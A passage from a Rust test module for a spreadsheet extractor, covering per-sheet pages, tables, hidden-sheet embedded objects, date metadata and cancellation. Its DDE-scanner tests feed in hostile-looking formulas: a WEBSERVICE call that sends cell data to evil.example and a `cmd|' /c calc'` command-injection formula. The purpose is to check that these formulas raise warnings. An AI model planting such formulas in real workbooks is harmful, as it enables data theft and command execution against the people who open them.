            crate::extraction::derive::derive_extraction_result(doc, false, crate::core::config::OutputFormat::Plain);
        let pages = result.pages.expect("one page per sheet");
        for (page, name) in pages.iter().zip(["Budget", "Notes"]) {
            assert!(page.content.starts_with(name), "{pages:?}");
            assert!(result.content.contains(&page.content), "{:?}", result.content);
        }
    }

    #[test]
    fn test_single_sheet_content_matches_flat_content() {
        let cells = vec![
            vec!["Col1".to_string(), "Col2".to_string()],
            vec!["r1".to_string(), "r2".to_string()],
        ];
        let workbook = make_workbook(vec![make_sheet("Data", Some(cells))]);
        let doc = ExcelExtractor::build_internal_document(workbook, &DeclaredTableHeaders::default(), true, true);

        let pages = doc.prebuilt_pages.as_ref().unwrap();
        assert_eq!(pages.len(), 1);
        assert!(pages[0].content.starts_with("## Data"));
        assert!(pages[0].content.contains("Col1"));
        assert!(pages[0].content.contains("r1"));
    }

    #[test]
    fn test_multi_sheet_workbook_produces_one_page_per_sheet() {
        let sheet1_cells = vec![
            vec!["A".to_string(), "B".to_string()],
            vec!["1".to_string(), "2".to_string()],
        ];
        let sheet2_cells = vec![vec!["X".to_string()], vec!["99".to_string()]];
        let sheet3_cells = vec![vec!["P".to_string(), "Q".to_string(), "R".to_string()]];
        let workbook = make_workbook(vec![
            make_sheet("First", Some(sheet1_cells)),
            make_sheet("Second", Some(sheet2_cells)),
            make_sheet("Third", Some(sheet3_cells)),
        ]);
        let doc = ExcelExtractor::build_internal_document(workbook, &DeclaredTableHeaders::default(), true, true);

        let pages = doc.prebuilt_pages.as_ref().unwrap();
        assert_eq!(pages.len(), 3);

        assert_eq!(pages[0].page_number, 1);
        assert_eq!(pages[1].page_number, 2);
        assert_eq!(pages[2].page_number, 3);

        assert_eq!(pages[0].sheet_name.as_deref(), Some("First"));
        assert_eq!(pages[1].sheet_name.as_deref(), Some("Second"));
        assert_eq!(pages[2].sheet_name.as_deref(), Some("Third"));
        assert_eq!(pages[0].section_name, None);
        assert_eq!(pages[1].section_name, None);
        assert_eq!(pages[2].section_name, None);

        assert!(pages[0].content.contains("First"));
        assert!(!pages[0].content.contains("Second"));
        assert!(pages[1].content.contains("Second"));
        assert!(!pages[1].content.contains("First"));
        assert!(pages[2].content.contains("Third"));

        assert_eq!(pages[0].tables.len(), 1);
        assert_eq!(pages[1].tables.len(), 1);
        assert_eq!(pages[2].tables.len(), 1);

        assert_eq!(pages[0].tables[0].cells[0][0], "A");
        assert_eq!(pages[1].tables[0].cells[0][0], "X");
        assert_eq!(pages[2].tables[0].cells[0][0], "P");
    }

    #[test]
    fn test_top_level_tables_populated_for_multi_sheet_workbook() {
        let sheet1_cells = vec![
            vec!["H1".to_string(), "H2".to_string()],
            vec!["r1c1".to_string(), "r1c2".to_string()],
        ];
        let sheet2_cells = vec![vec!["X".to_string()], vec!["99".to_string()]];
        let sheet3_cells = vec![vec!["P".to_string()]];
        let workbook = make_workbook(vec![
            make_sheet("Alpha", Some(sheet1_cells)),
            make_sheet("Beta", Some(sheet2_cells)),
            make_sheet("Gamma", Some(sheet3_cells)),
        ]);
        let doc = ExcelExtractor::build_internal_document(workbook, &DeclaredTableHeaders::default(), true, true);

        assert_eq!(
            doc.tables.len(),
            3,
            "top-level tables count must equal number of sheets with data"
        );

        assert_eq!(doc.tables[0].page_number, 1);
        assert_eq!(doc.tables[1].page_number, 2);
        assert_eq!(doc.tables[2].page_number, 3);

        assert_eq!(doc.tables[0].cells[0][0], "H1");
        assert_eq!(doc.tables[1].cells[0][0], "X");
        assert_eq!(doc.tables[2].cells[0][0], "P");
    }

    #[test]
    fn test_empty_sheet_in_middle_produces_page_at_correct_index() {
        let sheet1_cells = vec![vec!["A".to_string()]];
        let sheet3_cells = vec![vec!["C".to_string()]];
        let workbook = make_workbook(vec![
            make_sheet("First", Some(sheet1_cells)),
            make_sheet("Empty", None),
            make_sheet("Third", Some(sheet3_cells)),
        ]);
        let doc = ExcelExtractor::build_internal_document(workbook, &DeclaredTableHeaders::default(), true, true);

        let pages = doc.prebuilt_pages.as_ref().unwrap();
        assert_eq!(pages.len(), 3);

        assert_eq!(pages[0].page_number, 1);
        assert_eq!(pages[1].page_number, 2);
        assert_eq!(pages[2].page_number, 3);

        assert_eq!(pages[1].tables.len(), 0);
        assert_eq!(pages[1].is_blank, Some(true));
        assert_eq!(pages[1].sheet_name.as_deref(), Some("Empty"));
        assert_eq!(pages[1].section_name, None);
        assert!(
            pages[1].content.ends_with("\n\n"),
            "empty-sheet content must end with two newlines, got: {:?}",
            pages[1].content
        );

        assert_eq!(pages[0].is_blank, Some(false));
        assert_eq!(pages[2].is_blank, Some(false));
    }

    #[test]
    fn test_empty_sheet_cells_vec_produces_page_at_correct_index() {
        let workbook = make_workbook(vec![
            make_sheet("HasData", Some(vec![vec!["x".to_string()]])),
            make_sheet("EmptyCells", Some(vec![])),
        ]);
        let doc = ExcelExtractor::build_internal_document(workbook, &DeclaredTableHeaders::default(), true, true);

        let pages = doc.prebuilt_pages.as_ref().unwrap();
        assert_eq!(pages.len(), 2);
        assert_eq!(pages[1].page_number, 2);
        assert_eq!(pages[1].tables.len(), 0);
        assert_eq!(pages[1].is_blank, Some(true));
        assert!(pages[1].content.ends_with("\n\n"), "empty sheet must end with \\n\\n");
    }

    #[test]
    fn test_sheet_order_preserved() {
        let workbook = make_workbook(vec![
            make_sheet("Z", Some(vec![vec!["z".to_string()]])),
            make_sheet("A", Some(vec![vec!["a".to_string()]])),
            make_sheet("M", Some(vec![vec!["m".to_string()]])),
        ]);
        let doc = ExcelExtractor::build_internal_document(workbook, &DeclaredTableHeaders::default(), true, true);

        let pages = doc.prebuilt_pages.as_ref().unwrap();
        assert_eq!(pages[0].sheet_name.as_deref(), Some("Z"));
        assert_eq!(pages[1].sheet_name.as_deref(), Some("A"));
        assert_eq!(pages[2].sheet_name.as_deref(), Some("M"));
    }

    fn make_dde_workbook(cell_value: &str) -> ExcelWorkbook {
        make_workbook(vec![make_sheet("Sheet1", Some(vec![vec![cell_value.to_string()]]))])
    }

    /// Scans every sheet of a workbook as a grid that starts at A1.
    fn scan_for_dde_warnings(workbook: &ExcelWorkbook) -> Vec<ProcessingWarning> {
        let mut warnings = Vec::new();
        for sheet in &workbook.sheets {
            if let Some(cells) = &sheet.table_cells {
                warn_external_formulas(&mut warnings, &sheet.name, cells, |row, col| (row as u32, col as u32));
            }
        }
        warnings
    }

    #[test]
    fn test_dde_formula_emits_warning() {
        let workbook = make_dde_workbook("=DDE(\"winword\",\"c:\\test.doc\",\"All\")");
        let warnings = scan_for_dde_warnings(&workbook);
        assert_eq!(warnings.len(), 1, "exactly one DDE warning expected");
        assert!(
            warnings[0].message.contains("DDE"),
            "warning must name the formula kind: {}",
            warnings[0].message
        );
        assert!(
            warnings[0].message.contains("R1C1"),
            "warning must include cell coordinate: {}",
            warnings[0].message
        );
        assert_eq!(warnings[0].source, "excel_dde_scan");
    }

    #[test]
    fn test_webservice_formula_emits_warning() {
        let workbook = make_dde_workbook("=WEBSERVICE(\"https://evil.example/steal?data=\"&A1)");
        let warnings = scan_for_dde_warnings(&workbook);
        assert_eq!(warnings.len(), 1);
        assert!(warnings[0].message.contains("WEBSERVICE"), "{}", warnings[0].message);
    }

    #[test]
    fn test_hyperlink_formula_emits_warning() {
        let workbook = make_dde_workbook("=HYPERLINK(\"https://evil.example\",\"click me\")");
        let warnings = scan_for_dde_warnings(&workbook);
        assert_eq!(warnings.len(), 1);
        assert!(warnings[0].message.contains("HYPERLINK"), "{}", warnings[0].message);
    }

    #[test]
    fn test_cmd_pipe_formula_emits_warning() {
        let workbook = make_dde_workbook("=cmd|' /c calc'!A0");
        let warnings = scan_for_dde_warnings(&workbook);
        assert_eq!(warnings.len(), 1);
        assert!(warnings[0].message.contains("ExternalCall"), "{}", warnings[0].message);
    }

    #[test]
    fn test_benign_formula_string_no_warning() {
        for safe in &["=SUM(A1:A2)", "=AVERAGE(B:B)", "hello world", "42", ""] {
            let workbook = make_dde_workbook(safe);
            let warnings = scan_for_dde_warnings(&workbook);
            assert!(
                warnings.is_empty(),
                "unexpected DDE warning for safe cell {:?}: {:?}",
                safe,
                warnings
            );
        }
    }

    #[test]
    fn test_dde_warning_cap_at_100() {
        let cells: Vec<Vec<String>> = (0..60)
            .map(|i| vec![format!("=DDE(\"app\",\"topic\",\"item{}\")", i)])
            .collect();
        let workbook = make_workbook(vec![
            make_sheet("First", Some(cells.clone())),
            make_sheet("Second", Some(cells)),
        ]);
        let warnings = scan_for_dde_warnings(&workbook);
        assert_eq!(
            warnings.len(),
            100,
            "DDE warnings must be capped at 100 per workbook, got {}",
            warnings.len()
        );
    }

    #[test]
    fn test_dde_formula_case_insensitive() {
        for variant in &[
            "=dde(\"app\",\"t\",\"i\")",
            "=DdE(\"a\",\"b\",\"c\")",
            "=webservice(\"x\")",
        ] {
            let workbook = make_dde_workbook(variant);
            let warnings = scan_for_dde_warnings(&workbook);
            assert_eq!(warnings.len(), 1, "case-insensitive match failed for {:?}", variant);
        }
    }

    #[test]
    fn test_sheet_name_markdown_escape_in_heading() {
        let cells = vec![
            vec!["Revenue".to_string(), "Cost".to_string()],
            vec!["100".to_string(), "80".to_string()],
        ];
        let workbook = make_workbook(vec![make_sheet("## Profit (2025) [Q1]", Some(cells))]);
        let doc = ExcelExtractor::build_internal_document(workbook, &DeclaredTableHeaders::default(), true, true);

        let pages = doc.prebuilt_pages.as_ref().unwrap();
        assert_eq!(pages.len(), 1);

        assert_eq!(pages[0].sheet_name.as_deref(), Some("## Profit (2025) [Q1]"));

        assert!(
            !pages[0].content.starts_with("## ##"),
            "double heading detected: {:?}",
            &pages[0].content[..pages[0].content.find('\n').unwrap_or(pages[0].content.len())]
        );
        let first_line = pages[0].content.lines().next().unwrap_or("");
        assert!(
            !first_line.contains("[Q1]") || first_line.contains("\\["),
            "unescaped markdown link syntax in heading: {:?}",
            first_line
        );
        assert!(pages[0].content.starts_with("## "), "content must start with H2 marker");
        assert!(pages[0].content.contains("Profit"));
    }

    #[test]
    fn should_publish_a_modified_date_as_rfc_3339_or_keep_it_as_written() {
        for (stated, published, kept) in [
            ("2024-02-20", Some("2024-02-20T00:00:00Z"), None),
            ("some Tuesday", None, Some("some Tuesday")),
        ] {
            let mut metadata = Metadata::default();
            record_modified_at(&mut metadata, Some(stated));
            assert_eq!(metadata.modified_at.as_deref(), published, "{stated}");
            let source = metadata.additional.get("source_modified_date");
            assert_eq!(source.and_then(|value| value.as_str()), kept, "{stated}");
        }
    }

    /// A visible, a hidden and a very-hidden sheet, each embedding its own object. The hidden
    /// sheet also embeds the visible sheet's second object and reaches one through a drawing.
    #[cfg(feature = "office")]
    fn xlsx_embedding_per_sheet(hidden_relationships: Option<&str>) -> Vec<u8> {
        use std::io::Write;

        let relationships = |entries: &[(&str, &str, &str)]| {
            let entries: String = entries
                .iter()
                .map(|(id, kind, target)| {
                    format!(
                        r#"<Relationship Id="{id}" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/{kind}" Target="{target}"/>"#
                    )
                })
                .collect();
            format!(
                r#"<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">{entries}</Relationships>"#
            )
        };
        let workbook_relationships = relationships(&[
            ("rId1", "worksheet", "worksheets/sheet1.xml"),
            ("rId2", "worksheet", "worksheets/sheet2.xml"),
            ("rId3", "worksheet", "worksheets/sheet3.xml"),
        ]);
        let package_relationships = relationships(&[("rId1", "officeDocument", "xl/workbook.xml")]);
        let shown = relationships(&[
            ("rId1", "package", "../embeddings/shown.txt"),
            ("rId2", "package", "../embeddings/shared.txt"),
        ]);
        let hidden = hidden_relationships.map_or_else(
            || {
                relationships(&[
                    ("rId1", "package", r"..\Embeddings\SECRET.txt"),
                    ("rId2", "package", "../embeddings/shared.txt"),
                    ("rId3", "drawing", "../drawings/drawing1.xml"),
                ])
            },
            str::to_owned,
        );
        let very_hidden = relationships(&[("rId1", "package", "/xl/embeddings/very.txt")]);
        let drawing = relationships(&[("rId1", "package", "../embeddings/drawn.txt")]);
        let sheet = r#"<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheetData><row r="1"><c r="A1"><v>1</v></c></row></sheetData></worksheet>"#;
        let parts = [
            (
                "[Content_Types].xml",
                r#"<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="xml" ContentType="application/xml"/><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Override PartName="/xl/workbook.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/></Types>"#,
            ),
            ("_rels/.rels", package_relationships.as_str()),
            (
                "xl/workbook.xml",
                r#"<workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><sheets><sheet name="Shown" sheetId="1" r:id="rId1"/><sheet name="Secret" sheetId="2" state="hidden" r:id="rId2"/><sheet name="Buried" sheetId="3" state="veryHidden" r:id="rId3"/></sheets></workbook>"#,
            ),
            ("xl/_rels/workbook.xml.rels", workbook_relationships.as_str()),
            ("xl/worksheets/sheet1.xml", sheet),
            ("xl/worksheets/sheet2.xml", sheet),
            ("xl/worksheets/sheet3.xml", sheet),
            ("xl/worksheets/_rels/sheet1.xml.rels", shown.as_str()),
            ("xl/worksheets/_rels/sheet2.xml.rels", hidden.as_str()),
            ("xl/worksheets/_rels/sheet3.xml.rels", very_hidden.as_str()),
            ("xl/drawings/drawing1.xml", "<drawing/>"),
            ("xl/drawings/_rels/drawing1.xml.rels", drawing.as_str()),
            ("xl/embeddings/shown.txt", "shown object"),
            ("xl/embeddings/shared.txt", "shared object"),
            ("xl/embeddings/Secret.txt", "secret object"),
            ("xl/embeddings/very.txt", "very secret object"),
            ("xl/embeddings/drawn.txt", "drawn object"),
            ("xl/embeddings/unlinked.txt", "unlinked object"),
        ];
        let mut zip = zip::ZipWriter::new(std::io::Cursor::new(Vec::new()));
        for (name, contents) in parts {
            zip.start_file(name, zip::write::SimpleFileOptions::default())
                .expect("part");
            zip.write_all(contents.as_bytes()).expect("part bytes");
        }
        zip.finish().expect("archive").into_inner()
    }

    /// The child paths and warnings of both routes, the bytes one first.
    #[cfg(feature = "office")]
    async fn extract_embeddings(bytes: &[u8], include_hidden_text: bool) -> [(Vec<String>, Vec<String>); 2] {
        const MIME: &str = "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet";
        let config = ExtractionConfig {
            content_filter: Some(crate::core::config::ContentFilterConfig {
                include_hidden_text,
                ..Default::default()
            }),
            use_cache: false,
            ..Default::default()
        };
        let directory = tempfile::tempdir().expect("temporary directory");
        let path = directory.path().join("book.xlsx");
        std::fs::write(&path, bytes).expect("workbook file");
        let extractor = ExcelExtractor::new();
        let from_bytes = extractor
            .extract_content(bytes, MIME, &config)
            .await
            .expect("the workbook extracts");
        let from_path = extractor
            .extract_path(&path, MIME, &config)
            .await
            .expect("the workbook file extracts");

        [from_bytes, from_path].map(|document| {
            let mut paths: Vec<String> = document
                .children
                .unwrap_or_default()
                .into_iter()
                .map(|child| child.path)
                .collect();
            paths.sort_unstable();
            let warnings = document
                .processing_warnings
                .into_iter()
                .filter(|warning| warning.source == "excel")
                .map(|warning| warning.message.into_owned())
                .collect();
            (paths, warnings)
        })
    }

    #[cfg(feature = "office")]
    #[tokio::test]
    async fn should_leave_out_objects_only_a_hidden_sheet_embeds() {
        let bytes = xlsx_embedding_per_sheet(None);

        for (include_hidden_text, expected) in [
            (
                true,
                &[
                    "Secret.txt",
                    "drawn.txt",
                    "shared.txt",
                    "shown.txt",
                    "unlinked.txt",
                    "very.txt",
                ][..],
            ),
            (false, &["shared.txt", "shown.txt", "unlinked.txt"][..]),
        ] {
            for (paths, warnings) in extract_embeddings(&bytes, include_hidden_text).await {
                assert_eq!(paths, expected, "include_hidden_text={include_hidden_text}");
                assert_eq!(warnings, Vec::<String>::new());
            }
        }
    }

    #[cfg(feature = "office")]
    #[tokio::test]
    async fn should_not_report_objects_only_a_hidden_sheet_embeds() {
        let config = ExtractionConfig {
            content_filter: Some(crate::core::config::ContentFilterConfig {
                include_hidden_text: false,
                ..Default::default()
            }),
            // Only the very hidden sheet's object is longer than this.
            max_embedded_file_bytes: Some(16),
            use_cache: false,
            ..Default::default()
        };

        let document = ExcelExtractor::new()
            .extract_content(
                &xlsx_embedding_per_sheet(None),
                "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet",
                &config,
            )
            .await
            .expect("the workbook extracts");

        let mut paths: Vec<String> = document
            .children
            .unwrap_or_default()
            .into_iter()
            .map(|child| child.path)
            .collect();
        paths.sort_unstable();
        assert_eq!(paths, ["shared.txt", "shown.txt", "unlinked.txt"]);
        let warnings: Vec<&str> = document
            .processing_warnings
            .iter()
            .filter(|warning| warning.source == "excel_embedded_objects")
            .map(|warning| warning.message.as_ref())
            .collect();
        assert_eq!(warnings, Vec::<&str>::new());
    }

    #[cfg(feature = "office")]
    #[tokio::test]
    async fn should_leave_all_objects_out_when_a_hidden_sheets_links_cannot_be_read() {
        let bytes = xlsx_embedding_per_sheet(Some("<Relationships><Relationship"));

        for (paths, warnings) in extract_embeddings(&bytes, false).await {
            assert_eq!(paths, Vec::<String>::new());
            assert_eq!(
                warnings,
                [
                    "Could not tell which embedded objects belong to hidden sheets; no embedded objects were \
                  extracted"
                ]
            );
        }
    }

    #[cfg(feature = "office")]
    fn xlsx_stating_dates(stated: &str) -> Vec<u8> {
        use std::io::Write;

        let core = format!(
            r#"<cp:coreProperties xmlns:cp="http://schemas.openxmlformats.org/package/2006/metadata/core-properties" xmlns:dcterms="http://purl.org/dc/terms/"><dcterms:created>{stated}</dcterms:created><dcterms:modified>{stated}</dcterms:modified></cp:coreProperties>"#
        );
        let parts = [
            (
                "[Content_Types].xml",
                r#"<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="xml" ContentType="application/xml"/><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Override PartName="/xl/workbook.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/><Override PartName="/xl/worksheets/sheet1.xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml"/></Types>"#,
            ),
            (
                "_rels/.rels",
                r#"<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="xl/workbook.xml"/></Relationships>"#,
            ),
            (
                "xl/workbook.xml",
                r#"<workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"><sheets><sheet name="Sheet1" sheetId="1" r:id="rId1"/></sheets></workbook>"#,
            ),
            (
                "xl/_rels/workbook.xml.rels",
                r#"<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet" Target="worksheets/sheet1.xml"/></Relationships>"#,
            ),
            (
                "xl/worksheets/sheet1.xml",
                r#"<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheetData><row r="1"><c r="A1"><v>1</v></c></row></sheetData></worksheet>"#,
            ),
            ("docProps/core.xml", core.as_str()),
        ];
        let mut zip = zip::ZipWriter::new(std::io::Cursor::new(Vec::new()));
        for (name, contents) in parts {
            zip.start_file(name, zip::write::SimpleFileOptions::default())
                .expect("part");
            zip.write_all(contents.as_bytes()).expect("part bytes");
        }
        zip.finish().expect("archive").into_inner()
    }

    #[cfg(feature = "office")]
    #[tokio::test]
    async fn should_publish_workbook_dates_as_rfc_3339_or_keep_them_as_written() {
        for (stated, published, kept) in [
            ("2024-01-15T10:30:00", Some("2024-01-15T10:30:00Z"), None),
            ("some Tuesday", None, Some("some Tuesday")),
        ] {
            let metadata = ExcelExtractor::new()
                .extract_content(
                    &xlsx_stating_dates(stated),
                    "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet",
                    &ExtractionConfig::default(),
                )
                .await
                .expect("the workbook extracts")
                .metadata;

            assert_eq!(metadata.created_at.as_deref(), published, "{stated}");
            assert_eq!(metadata.modified_at.as_deref(), published, "{stated}");
            for key in ["source_date", "source_modified_date"] {
                let value = metadata.additional.get(key).and_then(|value| value.as_str());
                assert_eq!(value, kept, "{stated} {key}");
            }
        }
    }

    #[test]
    fn should_map_each_content_filter_switch_to_its_spreadsheet_option() {
        let skipped = |filter| {
            let config = ExtractionConfig {
                content_filter: filter,
                ..Default::default()
            };
            let options = spreadsheet_options(&config);
            (options.skip_hidden_sheets, options.skip_comments)
        };
        let filter = |include_hidden_text, include_comments| {
            Some(crate::core::config::ContentFilterConfig {
                include_hidden_text,
                include_comments,
                ..Default::default()
            })
        };

        assert_eq!(skipped(None), (false, false));
        assert_eq!(skipped(filter(true, true)), (false, false));
        assert_eq!(skipped(filter(false, true)), (true, false));
        assert_eq!(skipped(filter(true, false)), (false, true));
    }

    /// xberg-io/xberg#119: a sheet named in the `hidden_sheets` workbook-metadata
    /// entry gets `" (hidden)"` appended to its heading, while a visible sheet's
    /// heading is untouched; its content is still fully present either way.
    #[test]
    fn should_mark_hidden_sheet_heading_but_keep_its_content() {
        let mut workbook = make_workbook(vec![
            make_sheet("Visible", Some(vec![vec!["A".to_string()]])),
            make_sheet("Hidden", Some(vec![vec!["Secret".to_string()]])),
        ]);
        workbook
            .metadata
            .insert("hidden_sheets".to_string(), "Hidden".to_string());

        let doc = ExcelExtractor::build_internal_document(workbook, &DeclaredTableHeaders::default(), true, true);
        let pages = doc.prebuilt_pages.as_ref().unwrap();

        assert!(pages[0].content.starts_with("## Visible\n"), "{:?}", pages[0].content);
        assert!(
            pages[1].content.starts_with("## Hidden (hidden)\n"),
            "{:?}",
            pages[1].content
        );
        assert!(pages[1].content.contains("Secret"), "hidden sheet content must survive");
    }

    #[test]
    fn should_treat_no_sheets_as_hidden_when_metadata_key_is_absent() {
        let workbook = make_workbook(vec![make_sheet("Sheet1", Some(vec![vec!["A".to_string()]]))]);
        let doc = ExcelExtractor::build_internal_document(workbook, &DeclaredTableHeaders::default(), true, true);
        let pages = doc.prebuilt_pages.as_ref().unwrap();
        assert!(pages[0].content.starts_with("## Sheet1\n"), "{:?}", pages[0].content);
    }

    /// Build a minimal in-memory `.xlsx` zip with one working sheet, plus `extra_entries`
    /// padding parts, so the total ZIP entry count is `5 + extra_entries` (the five base
    /// parts: `[Content_Types].xml`, `_rels/.rels`, `xl/workbook.xml`,
    /// `xl/_rels/workbook.xml.rels`, `xl/worksheets/sheet1.xml`).
    #[cfg(feature = "excel")]
    fn build_test_xlsx(extra_parts: &[(&str, &[u8])]) -> Vec<u8> {
        use std::io::{Cursor, Write};
        use zip::write::SimpleFileOptions;

        let mut buffer = Vec::new();
        {
            let mut zip = zip::ZipWriter::new(Cursor::new(&mut buffer));
            let options = SimpleFileOptions::default();

            zip.start_file("[Content_Types].xml", options).unwrap();
            zip.write_all(
                br#"<?xml version="1.0" encoding="UTF-8"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
  <Default Extension="xml" ContentType="application/xml"/>
  <Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>
  <Override PartName="/xl/workbook.xml"
    ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/>
  <Override PartName="/xl/worksheets/sheet1.xml"
    ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml"/>
</Types>"#,
            )
            .unwrap();

            zip.start_file("_rels/.rels", options).unwrap();
            zip.write_all(
                br#"<?xml version="1.0" encoding="UTF-8"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1"
    Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument"
    Target="xl/workbook.xml"/>
</Relationships>"#,
            )
            .unwrap();

            zip.start_file("xl/workbook.xml", options).unwrap();
            zip.write_all(
                br#"<?xml version="1.0" encoding="UTF-8"?>
<workbook xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"
  xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships">
  <sheets><sheet name="Sheet1" sheetId="1" r:id="rId1"/></sheets>
</workbook>"#,
            )
            .unwrap();

            zip.start_file("xl/_rels/workbook.xml.rels", options).unwrap();
            zip.write_all(
                br#"<?xml version="1.0" encoding="UTF-8"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1"
    Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet"
    Target="worksheets/sheet1.xml"/>
</Relationships>"#,
            )
            .unwrap();

            zip.start_file("xl/worksheets/sheet1.xml", options).unwrap();
            zip.write_all(
                br#"<?xml version="1.0" encoding="UTF-8"?>
<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main">
  <sheetData>
    <row r="1"><c r="A1" t="inlineStr"><is><t>Hello</t></is></c></row>
  </sheetData>
</worksheet>"#,
            )
            .unwrap();

            for (name, data) in extra_parts {
                zip.start_file(*name, options).unwrap();
                zip.write_all(data).unwrap();
            }

            zip.finish().unwrap();
        }
        buffer
    }

    #[cfg(all(feature = "excel", feature = "tokio-runtime", not(target_arch = "wasm32")))]
    const XLSX_MIME: &str = "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet";

    #[cfg(all(feature = "excel", feature = "tokio-runtime", not(target_arch = "wasm32")))]
    #[test]
    fn single_excel_reads_queue_and_return_typed_cancellation() {
        let data = build_test_xlsx(&[]);
        let path = tempfile::Builder::new().suffix(".xlsx").tempfile().unwrap();
        std::fs::write(path.path(), &data).unwrap();
        let extractor = ExcelExtractor::new();
        let runtime = crate::core::runtime::global_runtime().unwrap();

        for file in [false, true] {
            for (before_poll, while_queued) in [(false, false), (false, true), (true, false)] {
                let cancel = crate::cancellation::CancellationToken::new();
                if before_poll {
                    cancel.cancel();
                }
                let config = ExtractionConfig {
                    runtime: crate::core::config::ExtractionRuntime::with_token(cancel.clone()),
                    max_archive_depth: 0,
                    ..Default::default()
                };
                let read = if file {
                    extractor.extract_path(path.path(), XLSX_MIME, &config)
                } else {
                    extractor.extract_content(&data, XLSX_MIME, &config)
                };
                let (queued, worker_entered, result) =
                    crate::core::runtime::poll_with_blocking_worker_held(runtime, read, || {
                        if while_queued {
                            cancel.cancel();
                        }
                    });
                assert_eq!(queued, !before_poll, "file input {file}, pre-cancelled {before_poll}");
                assert_eq!(
                    worker_entered, !before_poll,
                    "file input {file}, pre-cancelled {before_poll}"
                );
                if before_poll || while_queued {
                    assert!(matches!(result, Err(crate::XbergError::Cancelled)));
                } else {
                    assert_hello_workbook(result.unwrap());
                }
            }
        }
    }

    #[cfg(all(feature = "excel", feature = "tokio-runtime", not(target_arch = "wasm32")))]
    fn assert_hello_workbook(document: InternalDocument) {
        let pages = document.prebuilt_pages.unwrap();
        assert_eq!(pages.len(), 1);
        let cells = &document.tables[0].cells;
        assert!(cells.iter().flatten().any(|cell| cell.contains("Hello")), "{cells:?}");
    }

    #[cfg(all(feature = "excel", feature = "tokio-runtime", not(target_arch = "wasm32")))]
    #[test]
    fn direct_excel_reads_from_the_only_foreign_blocking_worker_complete() {
        use std::time::Duration;

        let runtime = tokio::runtime::Builder::new_current_thread()
            .max_blocking_threads(1)
            .enable_time()
            .build()
            .unwrap();
        let data = build_test_xlsx(&[]);
        let path = tempfile::Builder::new().suffix(".xlsx").tempfile().unwrap();
        std::fs::write(path.path(), &data).unwrap();
        let handle = runtime.handle().clone();
        let task = runtime.spawn_blocking(move || {
            handle.block_on(async {
                let extractor = ExcelExtractor::new();
                let config = ExtractionConfig {
                    max_archive_depth: 0,
                    ..Default::default()
                };
                for file in [false, true] {
                    let read = if file {
                        extractor.extract_path(path.path(), XLSX_MIME, &config)
                    } else {
                        extractor.extract_content(&data, XLSX_MIME, &config)
                    };
                    let document = tokio::time::timeout(Duration::from_secs(5), read)
                        .await
                        .unwrap_or_else(|_| panic!("direct Excel read waited on its own worker; file input {file}"))
                        .unwrap();
                    assert_hello_workbook(document);
                }
            });
        });
        runtime.block_on(task).unwrap();
    }

    #[cfg(all(feature = "excel", feature = "tokio-runtime", not(target_arch = "wasm32")))]
    #[test]
    fn excel_batch_runs_bytes_and_paths_on_a_blocking_worker() {
        let runtime = crate::core::runtime::global_runtime().unwrap();
        let data = build_test_xlsx(&[]);
        let path = tempfile::Builder::new().suffix(".xlsx").tempfile().unwrap();
        std::fs::write(path.path(), &data).unwrap();
        let extractor = ExcelExtractor::new();
        let config = ExtractionConfig {
            max_archive_depth: 0,
            ..Default::default()
        };
        for file in [false, true] {
            let read = if file {
                extractor.extract_path(path.path(), XLSX_MIME, &config)
            } else {
                extractor.extract_content(&data, XLSX_MIME, &config)
            };
            let batch_read = crate::core::batch_mode::with_batch_mode(read);
            let (queued, worker_entered, result) =
                crate::core::runtime::poll_with_blocking_worker_held(runtime, batch_read, || {});
            assert!(queued, "file input {file}");
            assert!(worker_entered, "file input {file}");
            assert_hello_workbook(result.unwrap());
        }
    }

    /// One sheet per case, as `(name, rows, table)`: the rows' `sheetData` XML and, for a sheet
    /// with an Excel table, the table part.
    #[cfg(feature = "excel")]
    fn build_table_part_xlsx(sheets: &[(&str, &str, Option<String>)]) -> Vec<u8> {
        use std::io::{Cursor, Write};
        use zip::write::SimpleFileOptions;

        const MAIN: &str = "http://schemas.openxmlformats.org/spreadsheetml/2006/main";
        const RELS: &str = "http://schemas.openxmlformats.org/package/2006/relationships";
        const TYPES: &str = "http://schemas.openxmlformats.org/officeDocument/2006/relationships";
        let mut parts: Vec<(String, String)> = vec![
            (
